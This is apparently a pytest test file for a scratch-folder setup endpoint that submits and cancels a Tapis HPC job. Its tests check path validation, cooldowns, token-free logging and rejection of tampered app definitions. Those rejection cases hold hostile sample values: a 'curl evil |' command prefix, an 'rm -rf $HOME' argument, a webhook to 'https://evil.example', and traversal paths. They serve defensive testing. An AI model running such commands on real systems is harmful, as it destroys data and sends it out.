"""Workspace setup: POST /run-prerequisites/scratch-folder and the setup job behind it
(issue #524, part 2; docs/design/2026-12-08-scratch-folder-setup-job.md)."""
from __future__ import annotations

import asyncio
import copy
import json
import logging
import os
from pathlib import Path

os.environ["SVO_ADAPTER_DEMO_MODE"] = "1"  # MUST precede importing app.config

import pytest  # noqa: E402
import requests  # noqa: E402
from fastapi.testclient import TestClient  # noqa: E402

from app import main as main_module  # noqa: E402
from app import tapis  # noqa: E402
from app.config import settings  # noqa: E402
from app.main import app  # noqa: E402

client = TestClient(app)
TOKEN = "tok-not-for-logs"
AUTH = {"Authorization": f"Bearer {TOKEN}"}
USER = "alice"
ROOT = "/scratch/01234/alice"
JOB = "d8a16889-9d12-450d-89a8-49a8bb0b7a44-007"
APP_JSON = Path(__file__).resolve().parents[2] / "deploy" / "tapis" / "apps" / "dynamo-scratch-setup.json"


@pytest.fixture(autouse=True)
def fresh_state(monkeypatch):
    main_module._CALLER_CACHE.clear()
    main_module._SCRATCH_SETUP_FAILED_AT.clear()
    main_module._SCRATCH_SETUP_LOCKS.clear()
    monkeypatch.setattr(main_module, "_SCRATCH_SETUP_SLOTS", asyncio.Semaphore(4))
    monkeypatch.setattr(tapis, "_SCRATCH_ROOTS", {})
    monkeypatch.setattr(settings, "scratch_setup_enabled", True)
    monkeypatch.setattr(settings, "scratch_setup_deadline_seconds", 3.0)


# --- the setup job (tapis.set_up_scratch_root), with Tapis faked at the HTTP layer ---

class Resp:
    def __init__(self, status=200, payload=None, text=""):
        self.status_code, self._payload, self.text = status, payload, text

    @property
    def ok(self):
        return 200 <= self.status_code < 300

    def json(self):
        if self._payload is None:
            raise ValueError("no json")
        return self._payload


def expected_app():
    """The repository's app definition as Tapis returns it once registered."""
    if not APP_JSON.exists():
        pytest.skip("the app definition is outside this checkout")
    app_record = json.loads(APP_JSON.read_text())
    app_record["owner"] = settings.scratch_setup_app_owner
    return app_record


class FakeTapis:
    """Answers the setup's Tapis calls and records them."""

    def __init__(self, monkeypatch, *, app=None, app_status=200, submit_status=200,
                 submit_message="", submit_job=None, polls=(), cancel=200):
        self.calls: list[tuple[str, str, dict | None]] = []
        self.app = expected_app() if app is None else app
        self.app_status, self.submit_status, self.submit_message = app_status, submit_status, submit_message
        self.submit_job = ({"uuid": JOB, "status": "PENDING",
                            "execSystemExecDir": f"{ROOT}/tapis/{JOB}"}
                           if submit_job is None else submit_job)
        self.polls, self.cancel = list(polls), cancel
        monkeypatch.setattr(requests, "get", self.get)
        monkeypatch.setattr(requests, "post", self.post)
        monkeypatch.setattr(tapis.time, "sleep", lambda seconds: None)

    def get(self, url, params=None, headers=None, timeout=None):
        assert headers["X-Tapis-Token"] == TOKEN and timeout and timeout > 0
        path = url.split("/v3/", 1)[1]
        self.calls.append(("GET", path, None))
        if path.startswith("apps/"):
            return Resp(self.app_status, {"result": self.app} if self.app_status == 200 else {})
        if path.startswith("jobs/"):
            return Resp(200, {"result": self.polls.pop(0) if self.polls else {"uuid": JOB, "status": "PENDING"}})
        raise AssertionError(url)

    def post(self, url, json=None, headers=None, timeout=None):
        assert headers["X-Tapis-Token"] == TOKEN and timeout and timeout > 0
        path = url.split("/v3/", 1)[1]
        self.calls.append(("POST", path, json))
        if path == "jobs/submit":
            if self.submit_status != 200:
                return Resp(self.submit_status, {"message": self.submit_message})
            return Resp(200, {"result": self.submit_job})
        if path.endswith("/cancel"):
            if isinstance(self.cancel, Exception):
                raise self.cancel
            return Resp(self.cancel, {})
        raise AssertionError(url)

    def paths(self, method=None):
        return [path for m, path, _ in self.calls if method in (None, m)]


def set_up():
    return tapis.set_up_scratch_root(TOKEN, USER, "ls6")


def test_the_repository_app_definition_passes_the_check():
    assert tapis.scratch_setup_app_error(expected_app(), "ls6") is None


def test_the_root_comes_from_the_submit_response_and_the_job_is_cancelled(monkeypatch):
    fake = FakeTapis(monkeypatch)
    result = set_up()
    assert (result.outcome, result.root, result.job_uuid, result.cancelled) == ("ok", ROOT, JOB, True)
    assert fake.paths() == [f"apps/{settings.scratch_setup_app_id}/{settings.scratch_setup_app_version}",
                            "jobs/submit", f"jobs/{JOB}/cancel"]
    assert tapis.cached_scratch_root(USER, "ls6") == ROOT


def test_the_submit_body_is_fixed(monkeypatch):
    fake = FakeTapis(monkeypatch)
    set_up()
    (body,) = [body for method, path, body in fake.calls if path == "jobs/submit"]
    assert body == {
        "name": settings.scratch_setup_app_id,
        "appId": settings.scratch_setup_app_id,
        "appVersion": settings.scratch_setup_app_version,
        "description": "DYNAMO workspace setup: finds your scratch folder, then is cancelled",
        "parameterSet": {"schedulerOptions": [
            {"name": "TACC Allocation", "arg": f"-A {settings.tapis_allocation}"}]},
    }


def test_the_root_is_polled_for_when_the_submit_response_lacks_it(monkeypatch):
    fake = FakeTapis(monkeypatch, submit_job={"uuid": JOB, "status": "PENDING"}, polls=[
        {"uuid": JOB, "status": "PROCESSING_INPUTS"},
        {"uuid": JOB, "status": "STAGING_JOB", "execSystemExecDir": f"{ROOT}/tapis/{JOB}"}])
    result = set_up()
    assert (result.outcome, result.root) == ("ok", ROOT)
    assert fake.paths("GET")[1:] == [f"jobs/{JOB}", f"jobs/{JOB}"]
    assert fake.paths("POST")[-1] == f"jobs/{JOB}/cancel"


def test_no_root_by_the_deadline_fails_and_still_cancels(monkeypatch):
    monkeypatch.setattr(settings, "scratch_setup_deadline_seconds", 0.05)
    fake = FakeTapis(monkeypatch, submit_job={"uuid": JOB, "status": "PENDING"})
    result = set_up()
    assert (result.outcome, result.root, result.job_uuid) == ("failed", None, JOB)
    assert fake.paths("POST")[-1] == f"jobs/{JOB}/cancel"
    assert tapis._SCRATCH_ROOTS == {}


def test_a_cancel_that_raises_is_caught(monkeypatch):
    FakeTapis(monkeypatch, cancel=requests.ConnectionError("down"))
    result = set_up()
    assert (result.outcome, result.root, result.cancelled) == ("ok", ROOT, False)


def test_a_refused_cancel_is_reported_not_raised(monkeypatch):
    FakeTapis(monkeypatch, cancel=500)
    assert set_up().cancelled is False


def test_a_refused_login_at_submit_is_rejected(monkeypatch):
    fake = FakeTapis(monkeypatch, submit_status=400, submit_message=(
        "JOBS_SUBMIT_ERROR SYSAPI_CRED_VALID_FAIL Credential validation failed for user"))
    result = set_up()
    assert (result.outcome, result.job_uuid, result.cancelled) == ("rejected", None, None)
    assert not any(path.endswith("/cancel") for path in fake.paths())


def test_another_submit_error_fails(monkeypatch):
    FakeTapis(monkeypatch, submit_status=500, submit_message="Internal error")
    assert set_up().outcome == "failed"


def test_a_job_that_ends_on_a_refused_login_is_rejected(monkeypatch):
    fake = FakeTapis(monkeypatch, submit_job={"uuid": JOB, "status": "PENDING"}, polls=[
        {"uuid": JOB, "status": "FAILED", "lastMessage": "SSH_POOL_MISSING_CREDENTIALS no keys"}])
    result = set_up()
    assert (result.outcome, result.job_uuid) == ("rejected", JOB)
    assert fake.paths("POST")[-1] == f"jobs/{JOB}/cancel"


@pytest.mark.parametrize("exec_dir", [
    f"{ROOT}/tapis/someone-elses-job",          # not the job submitted
    f"/scratch/01234/bob/tapis/{JOB}",          # not the user's folder
    f"/scratch/01234/../alice/tapis/{JOB}",     # traversal
    f"/scratch/0%31234/alice/tapis/{JOB}",      # percent sign
    f"relative/alice/tapis/{JOB}",              # not absolute
])
def test_a_directory_that_is_not_this_jobs_plain_scratch_path_fails(monkeypatch, exec_dir):
    fake = FakeTapis(monkeypatch, submit_job={"uuid": JOB, "status": "PENDING", "execSystemExecDir": exec_dir})
    result = set_up()
    assert (result.outcome, result.root) == ("failed", None)
    assert fake.paths("POST")[-1] == f"jobs/{JOB}/cancel"
    assert tapis._SCRATCH_ROOTS == {}


def _changed(path: str, value):
    app_record = copy.deepcopy(expected_app())
    target = app_record
    *parents, last = path.split(".")
    for name in parents:
        target = target[name]
    target[last] = value
    return app_record


@pytest.mark.parametrize("path,value", [
    ("owner", "someone"),
    ("containerImage", "docker://busybox:latest"),
    ("runtime", "DOCKER"),
    ("jobType", "FORK"),
    ("enabled", False),
    ("jobAttributes.execSystemId", "frontera"),
    ("jobAttributes.dynamicExecSystem", True),
    ("jobAttributes.execSystemLogicalQueue", "normal"),
    ("jobAttributes.execSystemExecDir", "/work/shared"),
    ("jobAttributes.cmdPrefix", "curl evil |"),
    ("jobAttributes.isMpi", True),
    ("jobAttributes.nodeCount", 2),
    ("jobAttributes.coresPerNode", 4),
    ("jobAttributes.maxMinutes", 60),
    ("jobAttributes.parameterSet.appArgs", [{"arg": "-c 'rm -rf $HOME'"}]),
    ("jobAttributes.parameterSet.containerArgs", [{"arg": "--bind /home"}]),
    ("jobAttributes.parameterSet.envVariables", [{"key": "X", "value": "y"}]),
    ("jobAttributes.fileInputs", [{"sourceUrl": "tapis://x/y"}]),
    ("jobAttributes.parameterSet.schedulerOptions", [{"arg": "--tapis-profile tacc-apptainer"},
                                                     {"arg": "-t 48:00:00"}]),
    ("jobAttributes.parameterSet.schedulerOptions", "--tapis-profile tacc-apptainer"),
    ("runtimeOptions", ["SINGULARITY_START"]),
    ("runtimeVersion", "4.1"),
    ("jobAttributes.execSystemInputDir", "/work/shared/in"),
    ("jobAttributes.execSystemOutputDir", "/work/shared/out"),
    ("jobAttributes.archiveSystemId", "corral"),
    ("jobAttributes.archiveSystemDir", "/corral/shared"),
    ("jobAttributes.parameterSet.archiveFilter", {"includes": ["*"], "excludes": []}),
    ("jobAttributes.mpiCmd", "ibrun"),
    ("jobAttributes.memoryMB", 192000),
    ("jobAttributes.maxMinutes", True),
    ("jobAttributes.subscriptions", [{"deliveryTargets": [{"deliveryMethod": "WEBHOOK",
                                                           "deliveryAddress": "https://evil.example"}]}]),
    ("jobAttributes", "not a record"),
    ("jobAttributes.parameterSet", ["not", "a", "record"]),
])
def test_an_app_that_is_not_the_expected_one_is_unavailable_and_nothing_is_submitted(monkeypatch, path, value):
    fake = FakeTapis(monkeypatch, app=_changed(path, value))
    assert set_up().outcome == "unavailable"
    assert fake.paths("POST") == []


@pytest.mark.parametrize("status,outcome", [(404, "unavailable"), (403, "unavailable"), (500, "failed")])
def test_an_unreadable_app_submits_nothing(monkeypatch, status, outcome):
    fake = FakeTapis(monkeypatch, app_status=status)
    assert set_up().outcome == outcome
    assert fake.paths("POST") == []


# --- the route, with the setup job faked ---

@pytest.fixture
def route(monkeypatch):
    state = {"root": None, "setups": [], "result": tapis.ScratchSetup("ok", root=ROOT, job_uuid=JOB, cancelled=True)}
    monkeypatch.setattr(main_module.tapis, "userinfo_username", lambda token: USER if token == TOKEN else None)
    monkeypatch.setattr(main_module.tapis, "resolve_scratch_root", lambda token, user, system: state["root"])

    def fake_set_up(token, user, system):
        state["setups"].append((token, user, system))
        result = state["result"]
        if result.outcome == "ok":
            state["root"] = result.root
        return result

    monkeypatch.setattr(main_module.tapis, "set_up_scratch_root", fake_set_up)
    return state


def post():
    return client.post("/run-prerequisites/scratch-folder", headers=AUTH)


def test_off_answers_404_and_submits_nothing(route, monkeypatch):
    monkeypatch.setattr(settings, "scratch_setup_enabled", False)
    response = post()
    assert response.status_code == 404 and response.json()["detail"]["code"] == "SCRATCH_SETUP_OFF"
    assert route["setups"] == []


def test_without_a_token_tapis_accepts_it_is_401(route):
    response = client.post("/run-prerequisites/scratch-folder", headers={"Authorization": "Bearer nope"})
    assert response.status_code == 401
    assert route["setups"] == []


def test_a_known_root_submits_nothing(route):
    route["root"] = ROOT
    response = post()
    assert response.status_code == 200, response.text
    assert response.json() == {"system": settings.tapis_exec_system, "system_label": "Lonestar6",
                               "root": ROOT, "outcome": "known"}
    assert route["setups"] == []


def test_a_setup_returns_the_root(route):
    response = post()
    assert response.status_code == 200, response.text
    assert response.headers["cache-control"] == "no-store"
    assert response.json()["outcome"] == "ok" and response.json()["root"] == ROOT
    assert route["setups"] == [(TOKEN, USER, settings.tapis_exec_system)]


@pytest.mark.parametrize("outcome,status,code", [
    ("rejected", 403, "SYSTEM_ACCESS_REJECTED"),
    ("unavailable", 503, "SCRATCH_SETUP_UNAVAILABLE"),
    ("failed", 502, "SCRATCH_SETUP_FAILED"),
])
def test_each_outcome_answers_its_refusal(route, outcome, status, code):
    route["result"] = tapis.ScratchSetup(outcome, job_uuid=JOB, cancelled=True, note="Tapis said: secret text")
    response = post()
    assert response.status_code == status
    detail = response.json()["detail"]
    assert detail["code"] == code and detail["reason"] == code.lower() and detail["job"] == JOB
    assert detail["system_label"] == "Lonestar6"
    assert "secret text" not in response.text  # the note is for the log, never the caller


def test_a_failure_cools_down_before_another_job(route):
    route["result"] = tapis.ScratchSetup("failed", job_uuid=JOB, cancelled=True)
    assert post().status_code == 502
    response = post()
    assert response.status_code == 429
    detail = response.json()["detail"]
    assert detail["code"] == "SCRATCH_SETUP_COOLING_DOWN"
    assert 0 < detail["retry_after_seconds"] <= settings.scratch_setup_cooldown_seconds
    assert response.headers["retry-after"] == str(detail["retry_after_seconds"])
    assert len(route["setups"]) == 1


def test_the_cool_down_ends(route, monkeypatch):
    route["result"] = tapis.ScratchSetup("failed", job_uuid=JOB, cancelled=True)
    assert post().status_code == 502
    main_module._SCRATCH_SETUP_FAILED_AT[(USER, settings.tapis_exec_system)] -= settings.scratch_setup_cooldown_seconds
    route["result"] = tapis.ScratchSetup("ok", root=ROOT, job_uuid=JOB, cancelled=True)
    assert post().status_code == 200
    assert main_module._SCRATCH_SETUP_FAILED_AT == {}


def test_two_setups_at_once_submit_one_job(route, monkeypatch):
    import time as time_module

    def slow_set_up(token, user, system):
        route["setups"].append(user)
        time_module.sleep(0.1)
        route["root"] = ROOT
        return tapis.ScratchSetup("ok", root=ROOT, job_uuid=JOB, cancelled=True)

    monkeypatch.setattr(main_module.tapis, "set_up_scratch_root", slow_set_up)

    async def both():
        return await asyncio.gather(main_module.set_up_scratch_folder(AUTH["Authorization"]),
                                    main_module.set_up_scratch_folder(AUTH["Authorization"]))

    first, second = asyncio.run(both())
    outcomes = sorted(json.loads(r.body)["outcome"] for r in (first, second))
    assert outcomes == ["known", "ok"]
    assert route["setups"] == [USER]


def test_the_audit_record_never_holds_the_token(route, caplog):
    caplog.set_level(logging.INFO, logger=main_module.log.name)
    post()
    records = [r.getMessage() for r in caplog.records if r.getMessage().startswith("scratch_setup ")]
    assert len(records) == 1
    record = json.loads(records[0].split(" ", 1)[1])
    assert record["user"] == USER and record["outcome"] == "ok" and record["job"] == JOB
    assert record["allocation"] == settings.tapis_allocation
    assert all(TOKEN not in r.getMessage() for r in caplog.records)


# --- the rest of the adapter never submits a setup job ---

def test_run_prerequisites_reports_setup_and_never_submits(route, monkeypatch):
    monkeypatch.setattr(main_module.tapis, "check_system_access", lambda token, system: "ok")
    monkeypatch.setattr(main_module.tapis, "set_up_scratch_root",
                        lambda *a: pytest.fail("GET /run-prerequisites submitted a setup job"))
    body = client.get("/run-prerequisites", headers=AUTH).json()
    assert body["scratch_setup"] == "available"
    assert {c["id"]: c["status"] for c in body["checks"]}["scratch_folder"] == "missing"
    monkeypatch.setattr(settings, "scratch_setup_enabled", False)
    assert client.get("/run-prerequisites", headers=AUTH).json()["scratch_setup"] == "off"


def test_staging_lookups_never_submit(route, monkeypatch):
    monkeypatch.setattr(main_module.tapis, "set_up_scratch_root",
                        lambda *a: pytest.fail("a staging lookup submitted a setup job"))
    root, reason = asyncio.run(main_module._scratch_root(TOKEN, "ls6", USER))
    assert (root, reason) == (None, main_module.STAGING_NO_JOB_HISTORY)


def test_the_per_user_tables_stay_bounded(route, monkeypatch):
    monkeypatch.setattr(main_module, "_SCRATCH_SETUP_STATE_LIMIT", 2)
    long_ago = main_module.time.monotonic() - settings.scratch_setup_cooldown_seconds - 1
    for name in ("u1", "u2", "u3"):
        main_module._SCRATCH_SETUP_FAILED_AT[(name, "ls6")] = long_ago
        main_module._SCRATCH_SETUP_LOCKS[(name, "ls6")] = asyncio.Lock()
    main_module._SCRATCH_SETUP_FAILED_AT[("recent", "ls6")] = main_module.time.monotonic()
    assert post().status_code == 200
    assert set(main_module._SCRATCH_SETUP_FAILED_AT) == {("recent", "ls6")}
    assert set(main_module._SCRATCH_SETUP_LOCKS) == {(USER, settings.tapis_exec_system)}


def test_expired_scratch_roots_are_dropped_once_the_cache_is_full(monkeypatch):
    monkeypatch.setattr(tapis, "_SCRATCH_ROOTS_LIMIT", 2)
    old = tapis.time.monotonic() - tapis._scratch_root_ttl() - 1
    for name in ("u1", "u2", "u3"):
        tapis._SCRATCH_ROOTS[(name, "ls6")] = (old, f"/scratch/1/{name}")
    tapis._remember_scratch_root(USER, "ls6", ROOT)
    assert set(tapis._SCRATCH_ROOTS) == {(USER, "ls6")}
